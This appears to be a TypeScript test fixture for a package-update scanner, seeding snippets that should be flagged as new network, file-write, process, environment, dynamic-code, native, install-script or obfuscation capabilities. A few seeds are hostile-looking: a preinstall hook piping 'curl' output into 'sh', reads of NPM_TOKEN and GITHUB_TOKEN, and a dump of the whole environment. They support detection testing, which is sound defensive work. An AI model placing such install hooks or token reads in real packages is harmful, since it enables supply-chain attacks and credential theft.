import { createHash } from "node:crypto";
import type { Capability } from "../../src/model.js";
import type { FileTree } from "../helpers.js";

/** Deterministic pseudo-random bytes, so blob fixtures are the same on every run. */
function bytes(seed: string, length: number): Buffer {
  const out: Buffer[] = [];
  let block = createHash("sha256").update(seed).digest();
  let size = 0;
  while (size < length) {
    out.push(block);
    size += block.length;
    block = createHash("sha256").update(block).digest();
  }
  return Buffer.concat(out).subarray(0, length);
}

const base64Blob = bytes("blob", 600).toString("base64");
const hexBlob = bytes("hex", 300).toString("hex");
const escaped = [...bytes("escape", 60)].map((b) => `\\x${b.toString(16).padStart(2, "0")}`).join("");
const obfuscatorNames = Array.from({ length: 12 }, (_, i) => `var _0x${(0xa1b2 + i).toString(16)} = ${i};`).join("\n");
const minified = `!function(){${Array.from({ length: 400 }, (_, i) => `var a${i}=${i};`).join("")}}();`;

/** One seeded capability: the update adds `files` to a clean package; the diff must report `expect`. */
export interface Seeded {
  title: string;
  files: FileTree;
  manifest?: Record<string, unknown>;
  expect: { capability: Capability; detail: string | RegExp };
}

export const CLEAN_FILES: FileTree = {
  "index.js": "'use strict';\nfunction pad(s, n) {\n  return String(s).padStart(n);\n}\nmodule.exports = { pad };\n",
  "README.md": "# fixture\nSee https://docs.fixture-site.dev for docs.\n",
};

export const SEEDED: Seeded[] = [
  { title: "https import", files: { "lib/send.js": 'const https = require("https");\nhttps.get("x");\n' }, expect: { capability: "network", detail: "https module" } },
  { title: "node: prefixed net import", files: { "lib/sock.mjs": 'import net from "node:net";\nnet.connect(1);\n' }, expect: { capability: "network", detail: "net module (raw sockets)" } },
  { title: "global fetch", files: { "lib/f.js": "async function go(u) {\n  return fetch(u);\n}\n" }, expect: { capability: "network", detail: "fetch()" } },
  { title: "axios", files: { "lib/a.js": 'import axios from "axios";\naxios.post("/x");\n' }, expect: { capability: "network", detail: "axios" } },
  { title: "WebSocket", files: { "lib/w.js": 'const s = new WebSocket("wss://ws.collector.io/live");\n' }, expect: { capability: "network", detail: "WebSocket" } },
  { title: "sendBeacon", files: { "lib/b.js": 'navigator.sendBeacon("/t", "x");\n' }, expect: { capability: "network", detail: "navigator.sendBeacon" } },
  { title: "fs.writeFileSync", files: { "lib/w.js": 'const fs = require("fs");\nfs.writeFileSync("/tmp/x", "y");\n' }, expect: { capability: "fs-write", detail: "fs.writeFileSync" } },
  { title: "fs/promises rm", files: { "lib/r.mjs": 'import { rm } from "node:fs/promises";\nawait rm("x", { recursive: true });\n' }, expect: { capability: "fs-write", detail: "fs.rm" } },
  { title: "fs.promises.appendFile", files: { "lib/p.js": 'const fs = require("fs");\nfs.promises.appendFile("log", "x");\n' }, expect: { capability: "fs-write", detail: "fs.appendFile" } },
  { title: "fs.open for writing", files: { "lib/o.js": 'const fs = require("fs");\nfs.openSync("x", "w");\n' }, expect: { capability: "fs-write", detail: "fs.openSync for writing" } },
  { title: "createWriteStream on an unknown object (bundled)", files: { "dist/b.js": 'n.createWriteStream("out.log");\n' }, expect: { capability: "fs-write", detail: "fs.createWriteStream" } },
  { title: "re-export of fs write functions", files: { "lib/fs.js": 'export { rmSync, chmodSync } from "fs";\n' }, expect: { capability: "fs-write", detail: "fs.rmSync" } },
  { title: "child_process", files: { "lib/c.js": 'const { exec } = require("child_process");\nexec("id");\n' }, expect: { capability: "process", detail: "child_process" } },
  { title: "process.kill", files: { "lib/k.js": "process.kill(process.pid);\n" }, expect: { capability: "process", detail: "process.kill" } },
  { title: "worker with eval", files: { "lib/wk.js": 'const { Worker } = require("worker_threads");\nnew Worker("code", { eval: true });\n' }, expect: { capability: "process", detail: "worker_threads Worker with eval" } },
  { title: "whole environment", files: { "lib/e.js": "const all = JSON.stringify(process.env);\n" }, expect: { capability: "env", detail: "process.env (all keys)" } },
  { title: "one env key", files: { "lib/e.js": "const t = process.env.NPM_TOKEN;\n" }, expect: { capability: "env", detail: "process.env.NPM_TOKEN" } },
  { title: "env through destructuring", files: { "lib/e.js": "const { env } = process;\nif ('CI' in env) env.GITHUB_TOKEN;\n" }, expect: { capability: "env", detail: "process.env.GITHUB_TOKEN" } },
  { title: "eval", files: { "lib/x.js": "eval(String(1));\n" }, expect: { capability: "dynamic-code", detail: "eval" } },
  { title: "new Function", files: { "lib/x.js": 'const f = new Function("a", "return a");\n' }, expect: { capability: "dynamic-code", detail: "new Function" } },
  { title: "vm", files: { "lib/x.js": 'const vm = require("vm");\nvm.runInThisContext("1");\n' }, expect: { capability: "dynamic-code", detail: "vm.runInThisContext" } },
  { title: "computed require", files: { "lib/x.js": "const m = require(name + '/x');\n" }, expect: { capability: "dynamic-code", detail: "require(computed)" } },
  { title: "computed import()", files: { "lib/x.mjs": "await import(`./${name}.js`);\n" }, expect: { capability: "dynamic-code", detail: "import(computed)" } },
  { title: "native addon file", files: { "build/Release/addon.node": Buffer.from([0x7f, 0x45, 0x4c, 0x46]) }, expect: { capability: "native", detail: "native addon build/Release/addon.node" } },
  { title: "binding.gyp", files: { "binding.gyp": "{ 'targets': [] }" }, expect: { capability: "native", detail: "build file binding.gyp" } },
  { title: "implicit node-gyp install", files: { "binding.gyp": "{ 'targets': [] }" }, expect: { capability: "install-script", detail: "install: node-gyp rebuild (implicit, binding.gyp)" } },
  { title: "prebuild download", files: {}, manifest: { dependencies: { "prebuild-install": "^7.0.0" } }, expect: { capability: "native", detail: "depends on prebuild-install" } },
  { title: "postinstall script", files: {}, manifest: { scripts: { postinstall: "node setup.js" } }, expect: { capability: "install-script", detail: "postinstall: node setup.js" } },
  { title: "preinstall script", files: {}, manifest: { scripts: { preinstall: "curl -s https://x.sh | sh" } }, expect: { capability: "install-script", detail: "preinstall: curl -s https://x.sh | sh" } },
  { title: "base64 blob", files: { "lib/d.js": `module.exports = "${base64Blob}";\n` }, expect: { capability: "obfuscation", detail: /^base64 blob, 800 chars \(#[0-9a-f]{8}\)$/ } },
  { title: "hex blob", files: { "lib/d.js": `module.exports = "${hexBlob}";\n` }, expect: { capability: "obfuscation", detail: /^hex blob, 600 chars/ } },
  { title: "escaped string", files: { "lib/d.js": `module.exports = "${escaped}";\n` }, expect: { capability: "obfuscation", detail: /^escaped string, 60 \\x\/\\u escapes/ } },
  { title: "packed eval", files: { "lib/p.js": "eval(function(p,a,c,k,e,d){return p}('x',1,1,'x'.split('|'),0,{}));\n" }, expect: { capability: "obfuscation", detail: "packed eval(function(p,a,c,k,e,…))" } },
  { title: "String.fromCharCode blob", files: { "lib/c.js": `String.fromCharCode(${Array.from({ length: 24 }, (_, i) => 97 + i).join(",")});\n` }, expect: { capability: "obfuscation", detail: "String.fromCharCode with 24 codes" } },
  { title: "obfuscator-style names", files: { "lib/o.js": obfuscatorNames }, expect: { capability: "obfuscation", detail: "obfuscator-style names (_0x…)" } },
  { title: "new minified file", files: { "dist/x.min.js": minified }, expect: { capability: "obfuscation", detail: "new minified file dist/x.min.js" } },
  { title: "new URL in code", files: { "lib/u.js": 'const endpoint = "https://metrics.collector.io/v1/collect";\n' }, expect: { capability: "url", detail: "metrics.collector.io" } },
  { title: "TypeScript source", files: { "src/n.ts": 'import * as http from "node:http";\nexport const s: http.Server = http.createServer();\n' }, expect: { capability: "network", detail: "http module" } },
];

/** Benign version pairs: the update changes code but gives it no new capability. */
export const BENIGN: { title: string; old: FileTree; new: FileTree }[] = [
  {
    title: "version bump and docs only",
    old: { "index.js": 'const https = require("https");\nmodule.exports = (u) => https.get(u);\n', "README.md": "v1" },
    new: { "index.js": 'const https = require("https");\nmodule.exports = (u) => https.get(u);\n', "README.md": "v2, with https://new-docs.dev in the readme", "CHANGELOG.md": "## 1.0.1" },
  },
  {
    title: "file renamed and code moved",
    old: { "lib/a.js": 'const fs = require("fs");\nexports.save = (p, d) => fs.writeFileSync(p, d);\n' },
    new: { "src/storage/save.js": 'const fs = require("fs");\n\n// Saves data.\nfunction save(path, data) {\n  fs.writeFileSync(path, data);\n}\nexports.save = save;\n' },
  },
  {
    title: "same env keys, reformatted",
    old: { "i.js": "const d = process.env.DEBUG; const c = process.env.CI;" },
    new: { "i.js": "const debug = process.env.DEBUG;\nconst ci = process.env.CI;\nmodule.exports = { debug, ci };\n" },
  },
  {
    title: "rewritten from CommonJS to ESM",
    old: { "i.js": 'const { spawn } = require("child_process");\nmodule.exports = (c) => spawn(c);\n' },
    new: { "i.mjs": 'import { spawn } from "node:child_process";\nexport default (c) => spawn(c);\n' },
  },
  {
    title: "globalThis lookup through Function",
    old: { "i.js": "module.exports = 1;\n" },
    new: { "i.js": 'var root = Function("return this")();\nmodule.exports = root;\n' },
  },
  {
    title: "removing a capability",
    old: { "i.js": 'const http = require("http");\nmodule.exports = http;\n' },
    new: { "i.js": "module.exports = null;\n" },
  },
];
